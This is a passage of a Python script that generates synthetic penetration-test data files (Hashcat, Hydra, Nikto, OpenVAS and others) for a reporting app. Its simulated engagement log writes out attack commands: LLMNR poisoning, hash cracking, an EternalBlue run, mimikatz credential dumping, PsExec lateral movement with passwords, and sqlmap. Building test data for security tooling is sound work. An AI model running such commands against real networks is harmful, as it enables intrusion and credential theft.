                "ObjectIdentifier": "S-1-5-21-3623811015-3361044348-30300820-502",
                "PrimaryGroupSID": "S-1-5-21-3623811015-3361044348-30300820-513",
            },
        ],
        "meta": {"methods": 29361, "type": "users", "count": 7, "version": 5},
    }

    filepath = "demo_bloodhound.json"
    with open(filepath, "w", encoding="utf-8") as f:
        json.dump(data, f, indent=2)

    print(f"[+] Generated {filepath} with {len(data['data'])} user objects")
    return filepath


# =============================================================================
# 8. HASHCAT POTFILE
# =============================================================================
def generate_hashcat_pot() -> str:
    """Generate demo_hashcat.pot — Hashcat potfile with cracked NTLM hashes.

    Args:
        None: Takes no arguments.

    Returns:
        str: The path to the generated file.

    Raises:
        IOError: If the file cannot be written.
    """
    entries = [
        "e02bc503339d51f71d913c245d35b50b:P@ssw0rd2024!",
        "c5a237b7e9d8e708d8436b6148a25fa1:Welcome1!",
        "7c3d2e8ecb34ae88b3f593b1a73fbfe1:SqlServer2024!",
        "31d6cfe0d16ae931b73c59d7e0c089c0:",
        "a4f49c406510bdcab6824ee7c30fd852:Summer2023!",
        "d3f2eb0c84e4a918b3c2e5f1a7d09b83:Password123",
        "8846f7eaee8fb117ad06bdd830b7586c:password",
        "f0d412bd764ffe552bc507a79a86a0b2:Backup2024!",
    ]

    filepath = "demo_hashcat.pot"
    with open(filepath, "w", encoding="utf-8") as f:
        for entry in entries:
            f.write(entry + "\n")

    print(f"[+] Generated {filepath} with {len(entries)} cracked hashes")
    return filepath


# =============================================================================
# 9. HYDRA LOG
# =============================================================================
def generate_hydra_log() -> str:
    """Generate demo_hydra.log — Hydra output with successful credential finds.

    Returns:
        str: The path to the generated file.
    """
    lines = [
        "Hydra v9.5 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).",
        "",
        "Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2024-01-15 11:15:00",
        "[WARNING] Many SSH configurations limit the number of parallel tasks, it is recommended to reduce the tasks: use -t 4",
        "[DATA] max 16 tasks per 1 server, overall 16 tasks, 1024 login tries (l:32/p:32), ~64 tries per task",
        "[DATA] attacking ssh://10.0.0.5:22/",
        "[STATUS] 128.00 tries/min, 128 tries in 00:01h, 896 to do in 00:08h, 16 active",
        "[22][ssh] host: 10.0.0.5   login: admin   password: P@ssw0rd2024!",
        "[22][ssh] host: 10.0.0.5   login: jsmith   password: Welcome1!",
        "[STATUS] 256.00 tries/min, 256 tries in 00:02h, 768 to do in 00:04h, 16 active",
        "[22][ssh] host: 10.0.0.5   login: svc_backup   password: Backup2024!",
        "[22][ssh] host: 10.0.0.5   login: helpdesk   password: Password123",
        "[STATUS] attack finished for 10.0.0.5 (valid pair found)",
        "4 of 1024 target(s) completed, 4 valid password(s) found",
        "[WARNING] Writing restore file because 3 server scan(s) couldn't be completed",
        "Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2024-01-15 11:19:34",
    ]

    filepath = "demo_hydra.log"
    with open(filepath, "w", encoding="utf-8") as f:
        f.write("\n".join(lines) + "\n")

    print(f"[+] Generated {filepath} with {len(lines)} lines")
    return filepath


# =============================================================================
# 10. TESTSSL JSON
# =============================================================================
def generate_testssl_json() -> str:
    """Generate demo_testssl.json — testssl.sh JSON output with TLS findings.

    Returns:
        str: The path to the generated file.
    """
    data = {
        "scanResult": [
            {
                "targetHost": "10.0.0.15",
                "port": "443",
                "ip": "10.0.0.15/443",
                "rDNS": "WEBSVR01.corp.local",
                "serverBanner": "Apache/2.4.41 (Ubuntu)",
                "headerResponse": "HTTP/1.1 200 OK",
                "findings": [
                    {
                        "id": "BEAST",
                        "severity": "HIGH",
                        "finding": "VULNERABLE -- butass mitigation: TLS 1.2 or higher (which is present) mitigates the issue",
                        "cve": "CVE-2011-3389",
                        "cwe": "CWE-326",
                    },
                    {
                        "id": "POODLE_SSL",
                        "severity": "HIGH",
                        "finding": "VULNERABLE (SSLv3), uses SSLv3+CBC (check TLS_FALLBACK_SCSV)",
                        "cve": "CVE-2014-3566",
                        "cwe": "CWE-310",
                    },
                    {
                        "id": "SWEET32",
                        "severity": "MEDIUM",
                        "finding": "VULNERABLE, uses 64 bit block ciphers: DES-CBC3-SHA",
                        "cve": "CVE-2016-2183",
                        "cwe": "CWE-326",
                    },
                    {
                        "id": "RC4",
                        "severity": "MEDIUM",
                        "finding": "VULNERABLE (NOT ok): RC4-SHA RC4-MD5",
                        "cve": "CVE-2013-2566",
                        "cwe": "CWE-326",
                    },
                    {
                        "id": "cert_expirationStatus",
                        "severity": "CRITICAL",
                        "finding": "expired (2023-06-15 10:00 UTC)",
                        "cve": "",
                        "cwe": "",
                    },
                    {
                        "id": "cert_chain_of_trust",
                        "severity": "HIGH",
                        "finding": "NOT ok -- self-signed certificate",
                        "cve": "",
                        "cwe": "",
                    },
                    {
                        "id": "HSTS",
                        "severity": "LOW",
                        "finding": "not offered",
                        "cve": "",
                        "cwe": "",
                    },
                    {
                        "id": "weak_ciphers",
                        "severity": "MEDIUM",
                        "finding": "The following weak ciphers are offered: TLS_RSA_WITH_3DES_EDE_CBC_SHA, TLS_RSA_WITH_RC4_128_SHA",
                        "cve": "",
                        "cwe": "CWE-326",
                    },
                    {
                        "id": "SSLv3",
                        "severity": "HIGH",
                        "finding": "offered (NOT ok)",
                        "cve": "CVE-2014-3566",
                        "cwe": "CWE-310",
                    },
                    {
                        "id": "TLS1",
                        "severity": "LOW",
                        "finding": "offered (deprecated)",
                        "cve": "",
                        "cwe": "",
                    },
                ],
            }
        ],
        "scanTime": "2024-01-15T11:25:00Z",
    }

    filepath = "demo_testssl.json"
    with open(filepath, "w", encoding="utf-8") as f:
        json.dump(data, f, indent=2)

    print(
        f"[+] Generated {filepath} with {len(data['scanResult'][0]['findings'])} findings"  # type: ignore
    )
    return filepath


# =============================================================================
# 11. GOBUSTER OUTPUT
# =============================================================================
def generate_gobuster_txt() -> str:
    """Generate demo_gobuster.txt — Gobuster directory/file brute-force output.

    Returns:
        str: The path to the generated file.
    """
    lines = [
        "===============================================================",
        "Gobuster v3.6",
        "by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)",
        "===============================================================",
        "[+] Url:                     http://10.0.0.15",
        "[+] Method:                  GET",
        "[+] Threads:                 50",
        "[+] Wordlist:                /usr/share/wordlists/dirb/common.txt",
        "[+] Status codes:            200,204,301,302,307,401,403",
        "[+] User Agent:              gobuster/3.6",
        "[+] Timeout:                 10s",
        "===============================================================",
        "Starting gobuster in directory enumeration mode",
        "===============================================================",
        "/admin                (Status: 302) [Size: 0] [--> /admin/login]",
        "/admin/login          (Status: 200) [Size: 3847]",
        "/api                  (Status: 301) [Size: 178] [--> /api/]",
        "/api/v1               (Status: 200) [Size: 1245]",
        "/backup               (Status: 403) [Size: 199]",
        "/config               (Status: 403) [Size: 199]",
        "/css                  (Status: 301) [Size: 178] [--> /css/]",
        "/.env                 (Status: 200) [Size: 847]",
        "/.git/HEAD            (Status: 200) [Size: 23]",
        "/.git/config          (Status: 200) [Size: 312]",
        "/images               (Status: 301) [Size: 178] [--> /images/]",
        "/index.html           (Status: 200) [Size: 12485]",
        "/js                   (Status: 301) [Size: 178] [--> /js/]",
        "/login                (Status: 200) [Size: 4521]",
        "/phpmyadmin           (Status: 301) [Size: 178] [--> /phpmyadmin/]",
        "/robots.txt           (Status: 200) [Size: 134]",
        "/server-status        (Status: 403) [Size: 199]",
        "/uploads              (Status: 301) [Size: 178] [--> /uploads/]",
        "/wp-admin             (Status: 302) [Size: 0] [--> /wp-login.php]",
        "/wp-content           (Status: 301) [Size: 178] [--> /wp-content/]",
        "/wp-login.php         (Status: 200) [Size: 6310]",
        "",
        "===============================================================",
        "Finished",
        "===============================================================",
    ]

    filepath = "demo_gobuster.txt"
    with open(filepath, "w", encoding="utf-8") as f:
        f.write("\n".join(lines) + "\n")

    print(f"[+] Generated {filepath} with {len(lines)} lines")
    return filepath


# =============================================================================
# 12. NIKTO XML
# =============================================================================
def generate_nikto_xml() -> str:
    """Generate demo_nikto.xml — Nikto XML output with web vulnerability findings.

    Returns:
        str: The path to the generated file.
    """
    root = ET.Element("niktoscan")
    scandetails = ET.SubElement(
        root,
        "scandetails",
        targetip="10.0.0.15",
        targethostname="WEBSVR01.corp.local",
        targetport="80",
        targetbanner="Apache/2.4.41 (Ubuntu)",
        starttime="2024-01-15 11:30:00",
        sitename="http://10.0.0.15:80/",
        siteip="http://10.0.0.15:80/",
    )

    items = [
        {
            "id": "999103",
            "osvdbid": "0",
            "method": "GET",
            "description": "The X-Content-Type-Options header is not set. This could allow the user agent to render the content of the site in a different fashion to the MIME type.",
            "uri": "/",
            "namelink": "http://10.0.0.15:80/",
        },
        {
            "id": "999996",
            "osvdbid": "3092",
            "method": "GET",
            "description": "OSVDB-3092: /.env: Environment configuration file found. May contain database credentials, API keys, and sensitive configuration data.",
            "uri": "/.env",
            "namelink": "http://10.0.0.15:80/.env",
        },
        {
            "id": "999986",
            "osvdbid": "3268",
            "method": "GET",
            "description": "OSVDB-3268: /backup/: Directory indexing found. Backup files may contain sensitive data or source code.",
            "uri": "/backup/",
            "namelink": "http://10.0.0.15:80/backup/",
        },
        {
            "id": "999984",
            "osvdbid": "3233",
            "method": "GET",
            "description": "OSVDB-3233: /phpinfo.php: PHP information file found. Contains detailed server configuration and installed modules.",
            "uri": "/phpinfo.php",
            "namelink": "http://10.0.0.15:80/phpinfo.php",
        },
        {
            "id": "006544",
            "osvdbid": "6544",
            "method": "GET",
            "description": "OSVDB-6544: /.git/HEAD: Git repository found. Source code and version history may be recoverable.",
            "uri": "/.git/HEAD",
            "namelink": "http://10.0.0.15:80/.git/HEAD",
        },
        {
            "id": "003092",
            "osvdbid": "3092",
            "method": "GET",
            "description": "OSVDB-3092: /admin/: Admin login page found. Default credentials should be checked.",
            "uri": "/admin/",
            "namelink": "http://10.0.0.15:80/admin/",
        },
        {
            "id": "999971",
            "osvdbid": "0",
            "method": "GET",
            "description": "Cookie PHPSESSID created without the httponly flag. Cookie could be accessed by client-side JavaScript.",
            "uri": "/login",
            "namelink": "http://10.0.0.15:80/login",
        },
        {
            "id": "999100",
            "osvdbid": "0",
            "method": "GET",
            "description": "The anti-clickjacking X-Frame-Options header is not present. Site may be vulnerable to clickjacking/UI redressing attacks.",
            "uri": "/",
            "namelink": "http://10.0.0.15:80/",
        },
    ]

    for item_data in items:
        item = ET.SubElement(
            scandetails,
            "item",
            id=item_data["id"],
            osvdbid=item_data["osvdbid"],
            method=item_data["method"],
        )
        desc = ET.SubElement(item, "description")
        desc.text = item_data["description"]
        uri = ET.SubElement(item, "uri")
        uri.text = item_data["uri"]
        namelink = ET.SubElement(item, "namelink")
        namelink.text = item_data["namelink"]

    # Add statistics
    ET.SubElement(
        scandetails,
        "statistics",
        elapsed="42",
        itemsfound=str(len(items)),
        itemstested="6544",
        endtime="2024-01-15 11:30:42",
    )

    filepath = "demo_nikto.xml"
    xml_bytes = _prettify_xml(root)
    with open(filepath, "wb") as f:
        f.write(xml_bytes)

    print(f"[+] Generated {filepath} with {len(items)} findings")
    return filepath


# =============================================================================
# 13. OPENVAS XML
# =============================================================================
def generate_openvas_xml() -> str:
    """Generate demo_openvas.xml — OpenVAS XML report with vulnerability results.

    Returns:
        str: The path to the generated file.
    """
    root = ET.Element(
        "report",
        id="a1b2c3d4-e5f6-7890-abcd-ef1234567890",
        format_id="a994b278-1f62-11e1-96ac-406186ea4fc5",
        content_type="text/xml",
    )

    report_elem = ET.SubElement(root, "report", id="inner-report-001")
    results = ET.SubElement(report_elem, "results", start="1", max="100")

    findings = [
        {
            "host": "10.0.0.5",
            "port": "445/tcp",
            "nvt_oid": "1.3.6.1.4.1.25623.1.0.108011",
            "nvt_name": "Microsoft Windows SMB Server Multiple Vulnerabilities (MS17-010)",
            "cvss_base": "9.3",
            "family": "Windows : Microsoft Bulletins",
            "cve": "CVE-2017-0144",
            "threat": "High",
            "severity": "9.3",
            "description": "The remote Windows host is affected by multiple remote code execution vulnerabilities in the SMBv1 server. An unauthenticated, remote attacker can exploit these, via specially crafted SMB packets, to execute arbitrary code. MITRE ATT&CK: T1210",
            "tags": "solution=Apply the security update from Microsoft Security Bulletin MS17-010.|summary=EternalBlue SMB RCE|impact=Complete system compromise",
        },
        {
            "host": "10.0.0.15",
            "port": "443/tcp",
            "nvt_oid": "1.3.6.1.4.1.25623.1.0.103692",
            "nvt_name": "SSL/TLS: Certificate Expired",
            "cvss_base": "5.0",
            "family": "SSL and TLS",
            "cve": "",
            "threat": "Medium",
            "severity": "5.0",
            "description": "The SSL/TLS certificate has expired. Expired certificates are no longer trusted and may cause connectivity issues or security warnings for users.",
            "tags": "solution=Replace the certificate with a valid one.|summary=The SSL certificate has expired.|impact=Loss of trust, potential MitM attacks",
        },
        {
            "host": "10.0.0.10",
            "port": "3306/tcp",
            "nvt_oid": "1.3.6.1.4.1.25623.1.0.100152",
            "nvt_name": "MySQL / MariaDB Accessible from Remote",
            "cvss_base": "7.5",
            "family": "Databases",
            "cve": "",
            "threat": "High",
            "severity": "7.5",
            "description": "The MySQL/MariaDB database server is accessible from remote hosts. This may allow unauthorized access attempts including brute-force and SQL injection attacks. Access should be restricted to trusted hosts only.",
            "tags": "solution=Restrict access using firewall rules or MySQL bind-address configuration.|summary=MySQL accessible remotely|impact=Unauthorized database access",
        },
        {
            "host": "10.0.0.20",
            "port": "445/tcp",
            "nvt_oid": "1.3.6.1.4.1.25623.1.0.802726",
            "nvt_name": "SMB Signing Not Required",
            "cvss_base": "6.8",
            "family": "Windows",
            "cve": "",
            "threat": "Medium",
            "severity": "6.8",
            "description": "The remote SMB server does not enforce message signing. An attacker could exploit this to perform man-in-the-middle attacks or relay attacks against this host.",
            "tags": "solution=Enable SMB signing via Group Policy.|summary=SMB signing not enforced|impact=Relay and MitM attacks possible",
        },
        {
            "host": "10.0.0.15",
            "port": "80/tcp",
            "nvt_oid": "1.3.6.1.4.1.25623.1.0.11411",
            "nvt_name": "HTTP Directory Traversal",
            "cvss_base": "7.5",
            "family": "Web application abuses",
            "cve": "CVE-2002-0661",
            "threat": "High",
            "severity": "7.5",
            "description": "The remote web server is affected by a directory traversal vulnerability. An attacker can exploit this to read arbitrary files outside the web root directory, potentially exposing sensitive system files.",
            "tags": "solution=Upgrade the web server software and restrict access to sensitive paths.|summary=Directory traversal in web server|impact=Sensitive file exposure",
        },
        {
            "host": "10.0.0.25",
            "port": "3389/tcp",
            "nvt_oid": "1.3.6.1.4.1.25623.1.0.902658",
            "nvt_name": "Microsoft RDP NLA Not Enforced",
            "cvss_base": "4.3",
            "family": "Windows : Microsoft Bulletins",
            "cve": "",
            "threat": "Medium",
            "severity": "4.3",
            "description": "The Remote Desktop Protocol (RDP) service does not require Network Level Authentication (NLA). This allows unauthenticated users to reach the login screen, enabling brute-force and credential-stuffing attacks.",
            "tags": "solution=Enable NLA via Group Policy or System Properties.|summary=RDP NLA not enforced|impact=Increased brute-force attack surface",
        },
        {
            "host": "10.0.0.5",
            "port": "88/tcp",
            "nvt_oid": "1.3.6.1.4.1.25623.1.0.115001",
            "nvt_name": "Kerberos: AS-REP Roasting Possible",
            "cvss_base": "5.0",
            "family": "Windows",
            "cve": "",
            "threat": "Medium",
            "severity": "5.0",
            "description": "One or more user accounts in Active Directory do not require Kerberos pre-authentication. An attacker can request TGT data for these accounts and attempt offline password cracking.",
            "tags": "solution=Enable Kerberos pre-authentication for all accounts.|summary=AS-REP roastable accounts found|impact=Offline password cracking",
        },
    ]

    for f_data in findings:
        result = ET.SubElement(
            results, "result", id=f"result-{findings.index(f_data) + 1}"
        )

        host_elem = ET.SubElement(result, "host")
        host_elem.text = f_data["host"]

        port_elem = ET.SubElement(result, "port")
        port_elem.text = f_data["port"]

        nvt = ET.SubElement(result, "nvt", oid=f_data["nvt_oid"])
        nvt_name = ET.SubElement(nvt, "name")
        nvt_name.text = f_data["nvt_name"]
        cvss_base = ET.SubElement(nvt, "cvss_base")
        cvss_base.text = f_data["cvss_base"]
        family = ET.SubElement(nvt, "family")
        family.text = f_data["family"]
        if f_data["cve"]:
            cve = ET.SubElement(nvt, "cve")
            cve.text = f_data["cve"]
        tags = ET.SubElement(nvt, "tags")
        tags.text = f_data["tags"]

        threat = ET.SubElement(result, "threat")
        threat.text = f_data["threat"]

        severity = ET.SubElement(result, "severity")
        severity.text = f_data["severity"]

        description = ET.SubElement(result, "description")
        description.text = f_data["description"]

    # Report info
    report_info = ET.SubElement(report_elem, "report_format")
    report_info.text = "XML"
    scan_start = ET.SubElement(report_elem, "scan_start")
    scan_start.text = "2024-01-15T11:00:00Z"
    scan_end = ET.SubElement(report_elem, "scan_end")
    scan_end.text = "2024-01-15T11:45:00Z"

    filepath = "demo_openvas.xml"
    xml_bytes = _prettify_xml(root)
    with open(filepath, "wb") as f:
        f.write(xml_bytes)

    print(f"[+] Generated {filepath} with {len(findings)} findings")
    return filepath


# =============================================================================
# 14. CLIO EXPORT JSON
# =============================================================================
def generate_clio_export_json() -> str:
    """Generate demo_clio_export.json — Clio JSON export with engagement logs.

    Returns:
        str: The path to the generated file.
    """
    data = {
        "operation": {
            "name": "Corp Pentest Q1 2024",
            "startDate": "2024-01-15T09:00:00Z",
            "endDate": "2024-01-16T17:00:00Z",
            "client": "CORP.LOCAL",
            "scope": "10.0.0.0/24",
            "type": "Internal Penetration Test",
        },
        "logs": [
            {
                "id": "log-001",
                "timestamp": "2024-01-15T09:15:00Z",
                "hostname": "ATTACKER",
                "username": "root",
                "command": "whoami",
                "output": "root",
                "tags": ["recon", "initial-access"],
                "operator": "analyst1",
            },
            {
                "id": "log-002",
                "timestamp": "2024-01-15T09:16:00Z",
                "hostname": "ATTACKER",
                "username": "root",
                "command": "ifconfig eth0",
                "output": "eth0: inet 10.0.0.100 netmask 255.255.255.0",
                "tags": ["recon", "network"],
                "operator": "analyst1",
            },
            {
                "id": "log-003",
                "timestamp": "2024-01-15T09:20:00Z",
                "hostname": "ATTACKER",
                "username": "root",
                "command": "nmap -sn 10.0.0.0/24",
                "output": "Host 10.0.0.5 is up (0.001s latency).\nHost 10.0.0.10 is up (0.002s latency).\nHost 10.0.0.15 is up (0.001s latency).\nHost 10.0.0.20 is up (0.003s latency).\nHost 10.0.0.25 is up (0.002s latency).\n5 hosts up.",
                "tags": ["recon", "scanning", "network-discovery"],
                "operator": "analyst1",
            },
            {
                "id": "log-004",
                "timestamp": "2024-01-15T09:30:00Z",
                "hostname": "ATTACKER",
                "username": "root",
                "command": "nmap -sV -sC -p- 10.0.0.5",
                "output": "PORT     STATE SERVICE     VERSION\n22/tcp   open  ssh         OpenSSH 7.4\n88/tcp   open  kerberos    Microsoft Windows Kerberos\n135/tcp  open  msrpc       Microsoft Windows RPC\n389/tcp  open  ldap        Microsoft Windows AD LDAP\n445/tcp  open  microsoft-ds Windows Server 2019 SMB\n3389/tcp open  ms-wbt-server",
                "tags": ["recon", "scanning", "port-scan"],
                "operator": "analyst1",
            },
            {
                "id": "log-005",
                "timestamp": "2024-01-15T09:45:00Z",
                "hostname": "ATTACKER",
                "username": "root",
                "command": "nmap -sV -sC -p- 10.0.0.15",
                "output": "PORT     STATE SERVICE VERSION\n22/tcp   open  ssh     OpenSSH 8.2p1\n80/tcp   open  http    Apache httpd 2.4.41\n443/tcp  open  ssl/http Apache httpd 2.4.41\n8080/tcp open  http    Apache Tomcat 9.0.31",
                "tags": ["recon", "scanning", "port-scan"],
                "operator": "analyst2",
            },
            {
                "id": "log-006",
                "timestamp": "2024-01-15T10:00:00Z",
                "hostname": "ATTACKER",
                "username": "root",
                "command": "responder -I eth0 -wrf",
                "output": "[+] Listening for events...\n[*] [LLMNR] Poisoned answer sent to 10.0.0.25\n[HTTP] NTLMv2 hash captured for CORP\\jsmith",
                "tags": ["credential-access", "llmnr-poisoning"],
                "operator": "analyst1",
            },
            {
                "id": "log-007",
                "timestamp": "2024-01-15T10:15:00Z",
                "hostname": "ATTACKER",
                "username": "root",
                "command": "hashcat -m 5600 captured_hashes.txt /usr/share/wordlists/rockyou.txt",
                "output": "jsmith::CORP:...:Welcome1!\nsvc_backup::CORP:...:Backup2024!\n\nSession completed. 2 passwords recovered.",
                "tags": ["credential-access", "password-cracking"],
                "operator": "analyst1",
            },
            {
                "id": "log-008",
                "timestamp": "2024-01-15T10:30:00Z",
                "hostname": "ATTACKER",
                "username": "root",
                "command": "crackmapexec smb 10.0.0.5 -u admin -p 'P@ssw0rd2024!'",
                "output": "SMB  10.0.0.5  445  DC01  [+] CORP.LOCAL\\admin:P@ssw0rd2024! (Pwn3d!)",
                "tags": ["credential-access", "smb", "valid-credentials"],
                "operator": "analyst2",
            },
            {
                "id": "log-009",
                "timestamp": "2024-01-15T10:32:00Z",
                "hostname": "ATTACKER",
                "username": "root",
                "command": "python3 ms17_010_eternalblue.py 10.0.0.5",
                "output": "[+] Connection established\n[+] Target is VULNERABLE\n[*] Sending exploit payload...\n[+] Exploit completed! Meterpreter session opened.",
                "tags": ["exploitation", "ms17-010", "eternalblue"],
                "operator": "analyst1",
            },
            {
                "id": "log-010",
                "timestamp": "2024-01-15T10:33:00Z",
                "hostname": "DC01",
                "username": "SYSTEM",
                "command": "whoami",
                "output": "nt authority\\system",
                "tags": ["post-exploitation", "privilege-escalation"],
                "operator": "analyst1",
            },
            {
                "id": "log-011",
                "timestamp": "2024-01-15T10:35:00Z",
                "hostname": "DC01",
                "username": "SYSTEM",
                "command": "net user /domain",
                "output": "User accounts for \\\\DC01.CORP.LOCAL\n---\nAdministrator  Guest  krbtgt  jsmith  svc_sql  svc_backup  helpdesk  admin",
                "tags": ["post-exploitation", "enumeration", "domain-users"],
                "operator": "analyst1",
            },
            {
                "id": "log-012",
                "timestamp": "2024-01-15T10:36:00Z",
                "hostname": "DC01",
                "username": "SYSTEM",
                "command": "hashdump",
                "output": "Administrator:500:aad3b435b51404ee:e02bc503339d51f71d913c245d35b50b:::\nkrbtgt:502:aad3b435b51404ee:b889e0d47d6fe22c8f0463a717f460dc:::\njsmith:1104:aad3b435b51404ee:c5a237b7e9d8e708d8436b6148a25fa1:::\nsvc_sql:1103:aad3b435b51404ee:7c3d2e8ecb34ae88b3f593b1a73fbfe1:::",
                "tags": ["credential-access", "hashdump", "ntlm"],
                "operator": "analyst1",
            },
            {
                "id": "log-013",
                "timestamp": "2024-01-15T10:40:00Z",
                "hostname": "DC01",
                "username": "SYSTEM",
                "command": "mimikatz sekurlsa::logonpasswords",
                "output": "Authentication Id : 0 ; 996\nUser Name : svc_sql\nDomain : CORP\n * NTLM : 7c3d2e8ecb34ae88b3f593b1a73fbfe1\n * SHA1 : a4f49c406510bdcab6824ee7c30fd852e32329de",
                "tags": ["credential-access", "mimikatz", "credential-dumping"],
                "operator": "analyst1",
            },
            {
                "id": "log-014",
                "timestamp": "2024-01-15T11:00:00Z",
                "hostname": "ATTACKER",
                "username": "root",
                "command": "psexec.py CORP/admin:P@ssw0rd2024!@10.0.0.10",
                "output": "[*] Requesting shares on 10.0.0.10...\n[*] Found writable share ADMIN$\n[*] Uploading file...\n[*] Opening SVCManager on 10.0.0.10...\n[*] Creating service...\n[*] Starting service...\nMicrosoft Windows [Version 10.0.17763.1]\n(c) 2018 Microsoft Corporation.\nC:\\Windows\\system32>",
                "tags": ["lateral-movement", "psexec", "smb"],
                "operator": "analyst2",
            },
            {
                "id": "log-015",
                "timestamp": "2024-01-15T11:05:00Z",
                "hostname": "SQLDB01",
                "username": "SYSTEM",
                "command": "whoami",
                "output": "nt authority\\system",
                "tags": ["post-exploitation", "lateral-movement"],
                "operator": "analyst2",
            },
            {
                "id": "log-016",
                "timestamp": "2024-01-15T11:10:00Z",
                "hostname": "SQLDB01",
                "username": "SYSTEM",
                "command": 'sqlcmd -S localhost -Q "SELECT name FROM sys.databases"',
                "output": "name\n----\nmaster\nmsdb\nmodel\ntempdb\nwebapp_production\nhr_data\nfinance_2024",
                "tags": ["post-exploitation", "data-access", "database"],
                "operator": "analyst2",
            },
            {
                "id": "log-017",
                "timestamp": "2024-01-15T11:30:00Z",
                "hostname": "ATTACKER",
                "username": "root",
                "command": "psexec.py CORP/admin:P@ssw0rd2024!@10.0.0.20",
                "output": "[*] Requesting shares on 10.0.0.20...\n[*] Found writable share ADMIN$\n[*] Creating service...\n[*] Starting service...\nC:\\Windows\\system32>",
                "tags": ["lateral-movement", "psexec"],
                "operator": "analyst1",
            },
            {
                "id": "log-018",
                "timestamp": "2024-01-15T11:35:00Z",
                "hostname": "FILESVR01",
                "username": "SYSTEM",
                "command": "dir C:\\SharedDocs",
                "output": "Directory of C:\\SharedDocs\n01/10/2024  passwords.xlsx\n01/12/2024  network_diagram.vsd\n01/14/2024  IT_procedures.docx\n01/15/2024  employee_list.csv",
                "tags": ["post-exploitation", "data-access", "sensitive-files"],
                "operator": "analyst1",
            },
            {
                "id": "log-019",
                "timestamp": "2024-01-15T12:00:00Z",
                "hostname": "ATTACKER",
                "username": "root",
                "command": "sqlmap -u 'http://10.0.0.15/page?id=1' --dbs",
                "output": "[INFO] GET parameter 'id' is injectable\navailable databases [4]:\n[*] information_schema\n[*] mysql\n[*] performance_schema\n[*] webapp_production",
                "tags": ["exploitation", "sqli", "web-app"],
                "operator": "analyst2",
            },
            {
                "id": "log-020",
                "timestamp": "2024-01-15T12:30:00Z",
                "hostname": "ATTACKER",
                "username": "root",
                "command": "echo 'Engagement Day 1 Complete - Notes'",
                "output": "Engagement summary:\n- 5 hosts compromised (DC01, SQLDB01, WEBSVR01, FILESVR01, WS-PC042)\n- Domain Admin obtained via MS17-010 on DC01\n- Lateral movement via PsExec to SQLDB01 and FILESVR01\n- SQL injection found on WEBSVR01\n- Multiple credential sets recovered\n- Sensitive files identified on FILESVR01",
                "tags": ["notes", "summary"],
                "operator": "analyst1",
            },
        ],
    }

    filepath = "demo_clio_export.json"
    with open(filepath, "w", encoding="utf-8") as f:
        json.dump(data, f, indent=2)

    print(f"[+] Generated {filepath} with {len(data['logs'])} log entries")
    return filepath


# =============================================================================
# MAIN
# =============================================================================
def main():
    """Orchestrate the generation of all extended test data files for Project ASCENSION.

    This function acts as the primary controller, sequentially executing individual
    generator routines for each supported security tool. It provides detailed console
    feedback regarding the target environment configuration, tracks the success or
    failure of each generator, and compiles a final summary report detailing file
    paths and payload sizes.

    Raises:
        Exception: General exceptions encountered during individual file generation
            are gracefully caught, logged to standard output, and bypassed to ensure
            partial generation success.

    Returns:
        None: Executes side-effects including filesystem modification and standard
        output logging.
    """
    print("=" * 70)
    print("  Project ASCENSION — Extended Test Data Generator")
    print("=" * 70)
    print()
    print("  Target Network: 10.0.0.0/24")
    print("  Engagement Window: 2024-01-15 to 2024-01-16")
    print(f"  Domain: {DOMAIN}")
    print()
    print("  Hosts:")
    for ip, info in TARGETS.items():
        print(f"    {ip:15s}  {info['hostname']:12s}  ({info['os']})")
    print()
    print("-" * 70)

    generators = [
        ("Nuclei JSONL", generate_nuclei_jsonl),
        ("Metasploit spool log", generate_metasploit_log),
        ("Cobalt Strike log", generate_cobaltstrike_log),
        ("Responder log", generate_responder_log),
        ("CrackMapExec log", generate_crackmapexec_log),
        ("SQLMap log", generate_sqlmap_log),
        ("BloodHound JSON", generate_bloodhound_json),
        ("Hashcat potfile", generate_hashcat_pot),
        ("Hydra log", generate_hydra_log),
        ("testssl.sh JSON", generate_testssl_json),
        ("Gobuster output", generate_gobuster_txt),
        ("Nikto XML", generate_nikto_xml),
        ("OpenVAS XML", generate_openvas_xml),
        ("Clio export JSON", generate_clio_export_json),
    ]

    # Dynamically iterate through registered generators, executing them in sequence.
    # Individual failures are trapped to ensure the pipeline continues processing
    # subsequent tools, allowing for partial dataset generation.
    generated_files = []
    for name, gen_func in generators:
        try:
            filepath = gen_func()
            generated_files.append((name, filepath))
        except Exception as e:
            print(f"[!] ERROR generating {name}: {e}")

    print()
    print("=" * 70)
    print("  Generation Complete!")
    print("=" * 70)
    print()
    print(f"  {len(generated_files)}/{len(generators)} files generated successfully:")
    print()
    for name, filepath in generated_files:
        size = os.path.getsize(filepath)
        size_str = f"{size:,} bytes" if size < 1024 else f"{size / 1024:.1f} KB"
        print(f"    {filepath:<30s}  ({name}, {size_str})")
    print()
    print("  To use: Upload these files in the Live Ops tab of the Streamlit app")
    print("  All timestamps correlate within the 2024-01-15 engagement window.")
    print("=" * 70)


if __name__ == "__main__":
    main()
